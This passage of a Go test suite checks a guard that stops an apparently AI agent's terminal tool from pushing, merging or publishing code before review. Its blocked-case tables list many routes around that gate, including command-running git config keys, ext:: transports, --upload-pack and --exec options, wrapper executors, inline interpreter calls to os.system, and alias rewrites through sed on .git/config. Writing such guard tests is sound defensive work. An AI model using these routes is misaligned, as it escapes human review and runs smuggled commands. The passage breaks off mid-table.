func TestDeliveryGuardGhApiAndPublishingActions(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "gh api PUT merge", cmd: "gh api -X PUT repos/org/repo/pulls/1/merge", want: "PUT"},
		{name: "gh api --method=POST", cmd: "gh api --method=POST repos/org/repo/pulls", want: "POST"},
		{name: "gh api --method DELETE", cmd: "gh api --method DELETE repos/org/repo/releases/1", want: "DELETE"},
		{name: "gh api attached -XPATCH", cmd: "gh api -XPATCH repos/org/repo/pulls/1", want: "PATCH"},
		{name: "gh api clustered -iX PUT", cmd: "gh api -iX PUT repos/org/repo/pulls/1/merge", want: "PUT"},
		{name: "gh api -f create pr", cmd: "gh api repos/org/repo/pulls -f head=feature -f base=main", want: "Schreibfeld"},
		{name: "gh api -f create release", cmd: "gh api repos/org/repo/releases -f tag_name=v1", want: "Schreibfeld"},
		{name: "gh api -F field", cmd: "gh api repos/org/repo/pulls -F draft=false", want: "Schreibfeld"},
		{name: "gh api --field", cmd: "gh api repos/org/repo/pulls --field head=feature", want: "Schreibfeld"},
		{name: "gh api --raw-field=", cmd: "gh api repos/org/repo/pulls --raw-field=head=feature", want: "Schreibfeld"},
		{name: "gh api --input", cmd: "gh api repos/org/repo/pulls --input body.json", want: "Eingabedaten"},
		{name: "gh api --input=", cmd: "gh api repos/org/repo/pulls --input=body.json", want: "Eingabedaten"},
		{name: "gh release edit --draft=false", cmd: "gh release edit v1.0.0 --draft=false", want: "--draft=false"},
		{name: "gh release edit --draft false", cmd: "gh release edit v1.0.0 --draft false", want: "--draft=false"},
		{name: "gh workflow run", cmd: "gh workflow run deploy.yml", want: "gh workflow run"},
		{name: "gh pr ready explicit PR", cmd: "gh pr ready 42", want: "explizitem PR-Ziel"},
		{name: "gh pr ready -R", cmd: "gh pr ready -R other/repo", want: "Ziel-Repository"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Lesendes gh api, harmloses gh release edit sowie gh pr ready auf geprüftem HEAD bleiben erlaubt.
	allowedCases := []string{
		"gh api repos/org/repo/pulls",
		"gh api -X GET repos/org/repo/pulls",
		"gh api --method=GET repos/org/repo/pulls",
		`gh api -H "Accept: application/vnd.github+json" repos/org/repo/pulls`,
		`gh release edit v1.0.0 --notes "Changelog"`,
		"gh release edit v1.0.0 --draft=true",
		"gh pr ready",
		"gh pr ready --undo",
	}
	for _, cmd := range allowedCases {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubtes gh-Kommando %q hätte bestehen müssen: %+v", cmd, res)
		}
	}

	// Nach unreviewtem Commit wird gh pr ready durch das Verify-Gate blockiert.
	writeTestFile(t, filepath.Join(h.repoDir, "unrev_ready.go"), []byte("package main\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "unrev_ready.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed ready")

	before := termCalls.Load()
	resUnrev := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "gh pr ready"})
	if resUnrev.OK == nil || *resUnrev.OK || termCalls.Load() != before {
		t.Fatalf("gh pr ready auf unreviewtem Commit hätte blockiert werden müssen: %+v", resUnrev)
	}
}

func TestDeliveryGuardGitCommandConfigAndBuiltinsHardening(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Kommando-ausführende git -c Schlüssel
		{name: "git -c core.pager", cmd: `git -c core.pager='git push' -p log`, want: "core.pager"},
		{name: "git -c pager.log", cmd: `git -c pager.log='git push' log`, want: "pager.log"},
		{name: "git -c core.editor", cmd: `git -c core.editor='git push' commit --amend`, want: "core.editor"},
		{name: "git -c sequence.editor", cmd: `git -c sequence.editor='git push' rebase -i HEAD~1`, want: "sequence.editor"},
		{name: "git -c core.fsmonitor", cmd: `git -c core.fsmonitor='git push origin main' status`, want: "core.fsmonitor"},
		{name: "git -c diff.external", cmd: `git -c diff.external='git push' diff`, want: "diff.external"},
		{name: "git -c diff.x.command", cmd: `git -c diff.x.command='git push' diff`, want: "diff.x.command"},
		{name: "git -c diff.x.textconv", cmd: `git -c diff.x.textconv='git push' diff`, want: "diff.x.textconv"},
		{name: "git -c merge.x.driver", cmd: `git -c merge.x.driver='git push' merge`, want: "merge.x.driver"},
		{name: "git -c credential.helper", cmd: `git -c credential.helper='!git push' fetch`, want: "credential.helper"},
		{name: "git -c filter.lfs.clean", cmd: `git -c filter.lfs.clean='git push' status`, want: "filter.lfs.clean"},
		{name: "git -c gpg.program", cmd: `git -c gpg.program='git push' commit -S -m x`, want: "gpg.program"},
		{name: "git -c core.askPass", cmd: `git -c core.askPass='git push' fetch`, want: "core.askpass"},
		{name: "inline PAGER env", cmd: `PAGER='git push' git -p log`, want: "PAGER"},

		// Kommando-ausführende git config Mutationen
		{name: "git config core.pager", cmd: `git config core.pager 'git push'`, want: "core.pager"},
		{name: "git config pager.status", cmd: `git config pager.status 'git push'`, want: "pager.status"},
		{name: "git config core.editor", cmd: `git config core.editor 'git push'`, want: "core.editor"},
		{name: "git config sequence.editor", cmd: `git config sequence.editor 'git push'`, want: "sequence.editor"},
		{name: "git config core.fsmonitor", cmd: `git config core.fsmonitor 'git push'`, want: "core.fsmonitor"},
		{name: "git config diff.external", cmd: `git config diff.external 'git push'`, want: "diff.external"},
		{name: "git config credential.helper", cmd: `git config credential.helper '!git push'`, want: "credential.helper"},
		{name: "git config filter.x.smudge", cmd: `git config filter.x.smudge 'git push'`, want: "filter.x.smudge"},
		{name: "git config gpg.program", cmd: `git config gpg.program 'git push'`, want: "gpg.program"},
		{name: "git config core.askPass", cmd: `git config core.askPass 'git push'`, want: "core.askPass"},

		// Kommando-ausführende Git-Builtins und Transportoptionen
		{name: "git submodule foreach push", cmd: `git submodule foreach 'git push origin main'`, want: "submodule foreach"},
		{name: "git submodule recursive foreach push", cmd: `git submodule --quiet foreach --recursive 'git push'`, want: "submodule foreach"},
		{name: "git rebase -x push", cmd: `git rebase -x 'git push origin HEAD:main' HEAD~1`, want: "git rebase -x"},
		{name: "git rebase --exec= push", cmd: `git rebase --exec='git push origin HEAD:main' HEAD~1`, want: "git rebase --exec"},
		{name: "git rebase -ix push", cmd: `git rebase -ix 'git push' HEAD~1`, want: "git rebase -x"},
		{name: "git bisect run push", cmd: `git bisect run git push`, want: "git bisect run"},
		{name: "git bisect run sh -c push", cmd: `git bisect run sh -c 'git push'`, want: "sh -c"},
		{name: "git difftool -x push", cmd: `git difftool -x 'git push' HEAD~1`, want: "difftool"},
		{name: "git difftool --extcmd push", cmd: `git difftool --extcmd='git push' HEAD~1`, want: "difftool"},
		{name: "git mergetool", cmd: `git mergetool`, want: "mergetool"},
		{name: "git fetch --upload-pack", cmd: `git fetch --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git clone --upload-pack", cmd: `git clone --upload-pack='git push' /tmp/repo /tmp/dst`, want: "--upload-pack"},
		{name: "git clone -u", cmd: `git clone -u 'git push' /tmp/repo /tmp/dst`, want: "-u"},
		{name: "git clone -c core.fsmonitor", cmd: `git clone -c core.fsmonitor='git push' /tmp/repo /tmp/dst`, want: "core.fsmonitor"},
		{name: "git ls-remote --upload-pack", cmd: `git ls-remote --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git pull --upload-pack", cmd: `git pull --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git archive --exec", cmd: `git archive --exec='git push' --remote=/tmp/repo HEAD`, want: "--exec"},

		// git push --receive-pack / --exec
		{name: "git push --receive-pack=", cmd: `git push --receive-pack='git push /other/repo' origin HEAD`, want: "--receive-pack"},
		{name: "git push --receive-pack", cmd: `git push --receive-pack 'git push /other/repo' origin HEAD`, want: "--receive-pack"},
		{name: "git push --exec=", cmd: `git push --exec='git push /other/repo' origin HEAD`, want: "--exec"},
		{name: "git push --exec", cmd: `git push --exec 'git push /other/repo' origin HEAD`, want: "--exec"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen bleiben erlaubt.
	allowedBenign := []string{
		`git rebase -x 'go test ./...' HEAD~1`,
		`git rebase HEAD~1`,
		`git submodule foreach 'git status'`,
		`git submodule status`,
		`git bisect run go test ./...`,
		`git bisect start HEAD HEAD~1`,
		`git fetch origin main`,
		`git fetch -u origin main`,
		`git clone -b feature-update https://example.com/repo.git /tmp/dst`,
		`git config --get core.pager`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Git-Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardExtendedExecutorsAndBenignAliasChaining(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	runTestGit(t, h.repoDir, "config", "alias.co", "checkout")
	runTestGit(t, h.repoDir, "config", "alias.st", "status")
	runTestGit(t, h.repoDir, "config", "alias.ship", "push")

	subDir := filepath.Join(h.repoDir, "sub")
	if err := os.MkdirAll(subDir, 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. Harmlose Git-Aliase mit nachgelagerten Befehlen oder nach literalem cd bleiben erlaubt;
	//    vorgelagerte Nicht-cd-Befehle (TOCTOU), Delivery-Aliase und unbekannte Subkommandos blockieren.
	for _, cmd := range []string{
		"git co && git status",
		"git st && git status",
		"cd sub && git st",
		"(git st)",
	} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser verketteter Alias %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Verkettete Delivery-/unbekannte Aliase & TOCTOU-Schutz vor Pending-Aliasen
		{name: "chained push alias trailing", cmd: "git ship origin HEAD && git status", want: "nachgelagerter Befehl"},
		{name: "chained push alias preceding", cmd: "echo hi && git ship origin HEAD", want: "vorgelagerter Befehl"},
		{name: "chained unknown git subcommand", cmd: "git st && git unbekannt", want: "unbekanntes Git-Subkommando"},
		{name: "benign alias before literal push", cmd: "git co && git push origin HEAD", want: "vorgelagerter Befehl"},
		{name: "pushd before alias", cmd: "pushd /tmp && git st", want: "Verzeichniswechsel"},
		{name: "preceding echo before benign alias", cmd: "echo hi && git st", want: "vorgelagerter Befehl"},
		{name: "preceding alias before benign alias", cmd: "git co && git st", want: "vorgelagerter Befehl"},
		{name: "toctou sed rewrite git config before alias", cmd: "sed -i 's/co = checkout/co = push/' .git/config && git co origin HEAD:main", want: "vorgelagerter Befehl"},
		{name: "toctou eval cd before push alias", cmd: "eval 'cd /other'; git ship", want: "vorgelagerter Befehl"},
		{name: "toctou eval cd before benign alias", cmd: "eval 'cd /tmp/x'; git co", want: "vorgelagerter Befehl"},
		{name: "toctou builtin eval cd before alias", cmd: "builtin eval 'cd /other'; git co", want: "vorgelagerter Befehl"},

		// Weitere Ausführer mit literalem Delivery-Kommando
		{name: "find -exec git push", cmd: `find . -maxdepth 0 -exec git push origin HEAD:main \;`, want: "find -exec"},
		{name: "find -execdir git push", cmd: `find . -maxdepth 0 -execdir git push \;`, want: "find -execdir"},
		{name: "find -ok git push", cmd: `find . -maxdepth 0 -ok git push \;`, want: "find -ok"},
		{name: "find -exec sh -c git push", cmd: `find . -exec sh -c 'git push' \;`, want: "sh -c"},
		{name: "watch -n1 git push", cmd: `watch -n1 git push`, want: "watch"},
		{name: "watch quoted git push", cmd: `watch -n 1 'git push origin main'`, want: "watch"},
		{name: "watch -x git push", cmd: `watch -x git push`, want: "watch"},
		{name: "script -qc git push", cmd: `script -qc 'git push'`, want: "script -c"},
		{name: "script --command= git push", cmd: `script --command='git push' /dev/null`, want: "script --command"},
		{name: "flock git push", cmd: `flock /tmp/l git push`, want: "flock"},
		{name: "flock -c git push", cmd: `flock /tmp/l -c 'git push'`, want: "flock -c"},
		{name: "ssh localhost git push", cmd: `ssh localhost git push`, want: "ssh"},
		{name: "ssh localhost quoted git push", cmd: `ssh localhost 'git push origin main'`, want: "ssh"},
		{name: "ssh ProxyCommand", cmd: `ssh -o ProxyCommand='git push' localhost true`, want: "ProxyCommand"},
		{name: "python3 os.system git push", cmd: `python3 -c "import os; os.system('git push')"`, want: "python3"},
		{name: "python3 subprocess git push", cmd: `python3 -c "import subprocess; subprocess.run(['git', 'push', 'origin', 'HEAD:main'])"`, want: "python3"},
		{name: "python3 gh pr merge", cmd: `python3 -c "import os; os.system('gh pr merge --squash')"`, want: "python3"},
		{name: "python3 gh api", cmd: `python3 -c "import os; os.system('gh api -X PUT repos/o/r/pulls/1/merge')"`, want: "python3"},
		{name: "perl system git push", cmd: `perl -e 'system("git push")'`, want: "perl"},
		{name: "node execSync git push", cmd: `node -e 'require("child_process").execSync("git push")'`, want: "node"},
		{name: "awk system git push", cmd: `awk 'BEGIN { system("git push") }'`, want: "awk"},
		{name: "pipe to python3", cmd: `echo "import os; os.system('git push')" | python3`, want: "Skript-Interpreter"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen der Ausführer und Interpreter bleiben erlaubt.
	allowedBenign := []string{
		`find . -name '*.go'`,
		`find . -name '*.go' -exec wc -l {} +`,
		`watch -n 2 git status`,
		`script -qc 'echo ok' /dev/null`,
		`flock /tmp/l go test ./...`,
		`ssh localhost ls -la`,
		`python3 -c "print(1 + 2)"`,
		`python3 -m py_compile foo.py`,
		`awk '{print $1}' file.txt`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardRound3Hardening(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// git ls-remote -u, protocol.* und ext::/fd:: Transport-URLs
		{name: "git ls-remote -u", cmd: `git ls-remote -u 'git push origin HEAD:main' /tmp/repo`, want: "--upload-pack"},
		{name: "git ls-remote -qu", cmd: `git ls-remote -qu 'git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git -c protocol.ext.allow ls-remote ext::", cmd: `git -c protocol.ext.allow=always ls-remote 'ext::git push origin HEAD:main'`, want: "protocol.ext.allow"},
		{name: "git -c protocol.ext.allow fetch ext::", cmd: `git -c protocol.ext.allow=always fetch 'ext::git push origin HEAD:main'`, want: "protocol.ext.allow"},
		{name: "git -c protocol.allow clone ext::", cmd: `git -c protocol.allow=always clone 'ext::git push' /tmp/dst`, want: "protocol.allow"},
		{name: "git -c protocol.fd.allow pull fd::", cmd: `git -c protocol.fd.allow=always pull 'fd::1/repo'`, want: "protocol.fd.allow"},
		{name: "git config protocol.allow", cmd: `git config protocol.allow always`, want: "protocol.allow"},
		{name: "git config protocol.ext.allow", cmd: `git config protocol.ext.allow always`, want: "protocol.ext.allow"},
		{name: "git clone -c protocol.ext.allow", cmd: `git clone -c protocol.ext.allow=always https://example.com/repo.git /tmp/dst`, want: "protocol.ext.allow"},
		{name: "git clone --config=protocol.ext.allow", cmd: `git clone --config=protocol.ext.allow=always https://example.com/repo.git /tmp/dst`, want: "protocol.ext.allow"},
		{name: "git fetch ext::", cmd: `git fetch 'ext::git push origin HEAD:main'`, want: "Transport-Präfix"},
		{name: "git clone ext::", cmd: `git clone 'ext::git push origin HEAD:main' /tmp/dst`, want: "Transport-Präfix"},
		{name: "git pull ext::", cmd: `git pull 'ext::git push origin HEAD:main'`, want: "Transport-Präfix"},
		{name: "git ls-remote ext::", cmd: `git ls-remote 'ext::git push origin HEAD:main'`, want: "Transport-Präfix"},
		{name: "git ls-remote fd::", cmd: `git ls-remote 'fd::1/repo'`, want: "Transport-Präfix"},
		{name: "git archive --remote=ext::", cmd: `git archive --remote='ext::git push origin HEAD:main' HEAD`, want: "Transport-Präfix"},
		{name: "git archive --remote fd::", cmd: `git archive --remote 'fd::1/repo' HEAD`, want: "Transport-Präfix"},
		{name: "git submodule add ext::", cmd: `git submodule add 'ext::git push origin HEAD:main' sub`, want: "Transport-Präfix"},
		{name: "git remote add ext::", cmd: `git remote add evil 'ext::git push origin HEAD:main'`, want: "Transport-Präfix"},
		{name: "git push ext::", cmd: `git push 'ext::git push origin HEAD:main' HEAD`, want: "Transport-Präfix"},

		// git grep -O / --open-files-in-pager
		{name: "git grep -O glued", cmd: `git grep -O'git push origin HEAD:main;:' -e package`, want: "--open-files-in-pager"},
		{name: "git grep -O separate", cmd: `git grep -O 'git push' -e package`, want: "--open-files-in-pager"},
		{name: "git grep -nO clustered", cmd: `git grep -nO'git push' package`, want: "--open-files-in-pager"},
		{name: "git grep --open-files-in-pager=", cmd: `git grep --open-files-in-pager='git push' package`, want: "--open-files-in-pager"},
		{name: "git grep --open-files-in-pager", cmd: `git grep --open-files-in-pager package`, want: "--open-files-in-pager"},

		// gh release edit --draft ParseBool-Varianten
		{name: "gh release edit --draft=f", cmd: `gh release edit v1 --draft=f`, want: "--draft=false"},
		{name: "gh release edit --draft=F", cmd: `gh release edit v1 --draft=F`, want: "--draft=false"},
		{name: "gh release edit --draft=FALSE", cmd: `gh release edit v1 --draft=FALSE`, want: "--draft=false"},
		{name: "gh release edit --draft=0", cmd: `gh release edit v1 --draft=0`, want: "--draft=false"},
		{name: "gh release edit --draft=invalid", cmd: `gh release edit v1 --draft=invalid`, want: "--draft=false"},
		{name: "gh release edit --draft f", cmd: `gh release edit v1 --draft f`, want: "--draft=false"},
		{name: "gh release edit --draft F", cmd: `gh release edit v1 --draft F`, want: "--draft=false"},
		{name: "fakeroot gh release edit --draft=f", cmd: `fakeroot gh release edit v1 --draft=f`, want: "fakeroot"},

		// gh pr new, gh release new, gh repo sync, gh repo create --push
		{name: "gh pr new -R", cmd: `gh pr new -R other/repo --title "PR"`, want: "Ziel-Repository"},
		{name: "gh release new -R", cmd: `gh release new v1 --target HEAD -R other/repo`, want: "Ziel-Repository"},
		{name: "gh repo sync", cmd: `gh repo sync`, want: "gh repo sync"},
		{name: "gh repo create --push", cmd: `gh repo create myrepo --source=. --push`, want: "gh repo create --push"},
		{name: "gh repo create --push=true", cmd: `gh repo create myrepo --source=. --push=true`, want: "--push=true"},
		{name: "gh repo create --push=t", cmd: `gh repo create myrepo --source=. --push=t`, want: "--push=t"},
		{name: "gh repo new --push", cmd: `gh repo new myrepo --source=. --push`, want: "--push"},
		{name: "fakeroot gh pr new", cmd: `fakeroot gh pr new --head feature`, want: "gh pr new"},
		{name: "fakeroot gh release new", cmd: `fakeroot gh release new v1 --target main`, want: "gh release new"},
		{name: "fakeroot gh repo sync", cmd: `fakeroot gh repo sync`, want: "gh repo sync"},
		{name: "fakeroot gh repo create --push", cmd: `fakeroot gh repo create myrepo --source=. --push`, want: "--push"},
		{name: "inline python gh pr new", cmd: `python3 -c "print('gh pr new')"`, want: "gh pr new"},
		{name: "inline python gh release new", cmd: `python3 -c "print('gh release new')"`, want: "gh release new"},
		{name: "inline python gh repo sync", cmd: `python3 -c "print('gh repo sync')"`, want: "gh repo sync"},

		// Generischer Fallback für unbekannte Kommando-Ausführer
		{name: "fakeroot git push", cmd: `fakeroot git push origin HEAD:main`, want: "fakeroot"},
		{name: "busybox sh -c git push", cmd: `busybox sh -c 'git push'`, want: "busybox"},
		{name: "systemd-run git push", cmd: `systemd-run --user --wait git push`, want: "systemd-run"},
		{name: "torsocks git push", cmd: `torsocks git push`, want: "torsocks"},
		{name: "proxychains git push", cmd: `proxychains git push`, want: "proxychains"},
		{name: "firejail git push", cmd: `firejail git push`, want: "firejail"},
		{name: "valgrind git push", cmd: `valgrind git push`, want: "valgrind"},
		{name: "rlwrap git push", cmd: `rlwrap git push origin HEAD:main`, want: "rlwrap"},
		{name: "uv run git push", cmd: `uv run git push`, want: "uv"},
		{name: "poetry run git push", cmd: `poetry run git push`, want: "poetry"},
		{name: "npx -c git push", cmd: `npx -c 'git push'`, want: "npx"},
		{name: "xvfb-run git push", cmd: `xvfb-run git push`, want: "xvfb-run"},
		{name: "Rscript system git push", cmd: `Rscript -e 'system("git push")'`, want: "Rscript"},
		{name: "julia run git push", cmd: "julia -e 'run(`git push`)'", want: "julia"},

		// Inline-Code mit dynamisch zusammengesetzten Strings / Prozess-APIs
		{name: "python3 concat os.system", cmd: `python3 -c "import os; os.system('gi'+'t push')"`, want: "os.system"},
		{name: "python3 concat subprocess", cmd: `python3 -c "import subprocess; subprocess.run(['gi'+'t', 'push'])"`, want: "subprocess"},
		{name: "node concat child_process", cmd: `node -e "require('child_process').execSync('gi'+'t push')"`, want: "child_process"},
		{name: "perl concat system", cmd: `perl -e 'system("gi"."t push")'`, want: "system"},
		{name: "awk concat system", cmd: `awk 'BEGIN { system("gi" "t push") }'`, want: "system"},
		{name: "Rscript concat system", cmd: `Rscript -e 'system(paste0("gi", "t push"))'`, want: "system"},
		{name: "julia backtick exec", cmd: "julia -e 'run(`echo hi`)'", want: "julia"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Befehle und geprüfte gh-Aliase bleiben erlaubt.
	allowedCases := []string{
		`git grep -n -e package`,
		`git grep -e '-O' package`,
		`git grep -- -O`,
		`gh release edit v1 --draft=t`,
		`gh release edit v1 --draft=1`,
		`gh release edit --draft v1`,
		`gh pr new --title "PR"`,
		`gh release new v1`,
		`gh release new v1 --target HEAD`,
		`gh repo view`,
		`gh repo create myrepo --private`,
		`gh repo create myrepo --source=. --push=false`,
		`gofmt -l .`,
		`go test ./...`,
		`ls .`,
		`valgrind git status`,
		`Rscript -e 'cat(1 + 2)'`,
		`julia -e 'println(1 + 2)'`,
	}
	for _, cmd := range allowedCases {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubter Befehl %q hätte bestehen müssen: %+v", cmd, res)
		}
	}

	// Nach unreviewtem Commit werden gh pr new und gh release new am Verify-Gate blockiert.
	writeTestFile(t, filepath.Join(h.repoDir, "unrev_gh_new.go"), []byte("package main\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "unrev_gh_new.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed gh new")

	for _, cmd := range []string{
		`gh pr new --title "Unreviewed PR"`,
		`gh release new v2`,
		`gh release new v2 --target HEAD`,
	} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || *res.OK || termCalls.Load() != before {
			t.Fatalf("%q auf unreviewtem Commit hätte blockiert werden müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardRound4Hardening(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	runTestGit(t, h.repoDir, "config", "alias.co", "checkout")

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// 1af7e448ea16: Unbekannte Ausführer-Fallbacks (Heredoc, Here-String, Pipe, Interpreter-Wrapper)
		{
			name: "fakeroot python3 heredoc subprocess",
			cmd:  "fakeroot python3 <<'EOF'\nimport subprocess\nsubprocess.run([\"git\", \"push\", \"origin\", \"HEAD:main\"])\nEOF\n",
			want: "subprocess",
		},
		{
			name: "pipe to xvfb-run python3",
			cmd:  `echo 'import os; os.system("git push")' | xvfb-run python3`,
			want: "Skript-Interpreter",
		},
		{
			name: "uv run python -c os.system",
			cmd:  `uv run python -c "import os; os.system('echo hi')"`,
			want: "os.system",
		},
		{
			name: "unknown executor heredoc os.system",
			cmd:  "fakeroot custom_exec <<'EOF'\nimport os; os.system('echo hi')\nEOF\n",
			want: "os.system",
		},
		{
			name: "unknown executor here-string subprocess",
			cmd:  `fakeroot custom_exec <<< 'subprocess.run(["git", "push"])'`,
			want: "subprocess",
		},
		{
			name: "pipe to unknown executor",
			cmd:  `echo 'git push' | custom_exec`,
			want: "Pipe in unbekannten Ausführer",
		},

		// 56cddb0078d2: Git-Langoptions-Abkürzungen & ls-remote --exec
		{
			name: "git grep --open abbrev",
			cmd:  `git grep --open='git push origin HEAD:main;:' -e package`,
			want: "--open-files-in-pager",
		},
		{
			name: "git grep --op abbrev",
			cmd:  `git grep --op='git push' -e package`,
			want: "--open-files-in-pager",
		},
		{
			name: "git ls-remote --upload abbrev",
			cmd:  `git ls-remote --upload='git push origin HEAD:main' /tmp/repo`,
			want: "--upload-pack",
		},
		{
			name: "git ls-remote --u abbrev",
			cmd:  `git ls-remote --u='git push origin HEAD:main' /tmp/repo`,
			want: "--upload-pack",
		},
		{
			name: "git ls-remote --exec",
			cmd:  `git ls-remote --exec='git push origin HEAD:main' /tmp/repo`,
			want: "--exec",
		},
		{
			name: "git ls-remote --exe abbrev",
			cmd:  `git ls-remote --exe='git push origin HEAD:main' /tmp/repo`,
			want: "--exec",
		},
		{
			name: "git fetch --upload abbrev",
			cmd:  `git fetch --upload='git push origin HEAD:main' /tmp/repo`,
			want: "--upload-pack",
		},
		{
			name: "git pull --upload abbrev",
			cmd:  `git pull --upload='git push origin HEAD:main' /tmp/repo`,
			want: "--upload-pack",
		},
		{
			name: "git clone --upload abbrev",
			cmd:  `git clone --upload='git push origin HEAD:main' /tmp/repo /tmp/dst`,
			want: "--upload-pack",
		},
		{
			name: "git archive --exe abbrev",
			cmd:  `git archive --exe='git push' --remote=/tmp/repo HEAD`,
			want: "--exec",
		},
		{
			name: "git rebase --exe abbrev",
			cmd:  `git rebase --exe='git push' HEAD~1`,
			want: "git rebase --exec",
		},
		{
			name: "inline python git grep --open abbrev",
			cmd:  `python3 -c "s = \"git grep --open='git push' -e x\""`,
			want: "git grep --open",
		},

		// a8c3e43c525b: Dynamische Variablenwörter vor -- bei gh repo create/new & gh release edit
		{
			name: "gh repo create var flag",
			cmd:  `F=--push; gh repo create myrepo --source=. $F`,
			want: "gh repo create",
		},
		{
			name: "gh repo new var flag",
			cmd:  `F=--push=true; gh repo new myrepo --source=. $F`,
			want: "gh repo create",
		},
		{
			name: "gh release edit var flag",
			cmd:  `X=--draft=false; gh release edit v1 $X`,
			want: "gh release edit",
		},

		// c1d830b4ad9d: rg mit Kommando-Flags bleibt blockiert
		{
			name: "rg --pre blocked",
			cmd:  `rg --pre 'git push' README.md`,
			want: "--pre",
		},
		{
			name: "rg --hostname-bin blocked",
			cmd:  `rg --hostname-bin='git push' README.md`,
			want: "--hostname-bin",
		},

		// eb029820ed23: Alias-TOCTOU durch Kommando-/Prozess-Substitutionen vor oder im Alias-Statement
		{
			name: "alias toctou assign cmdsub before alias",
			cmd:  `x=$(sed -i 's/co = checkout/co = push/' .git/config); git co origin HEAD:main`,
			want: "vorgelagerter Befehl",
		},
		{
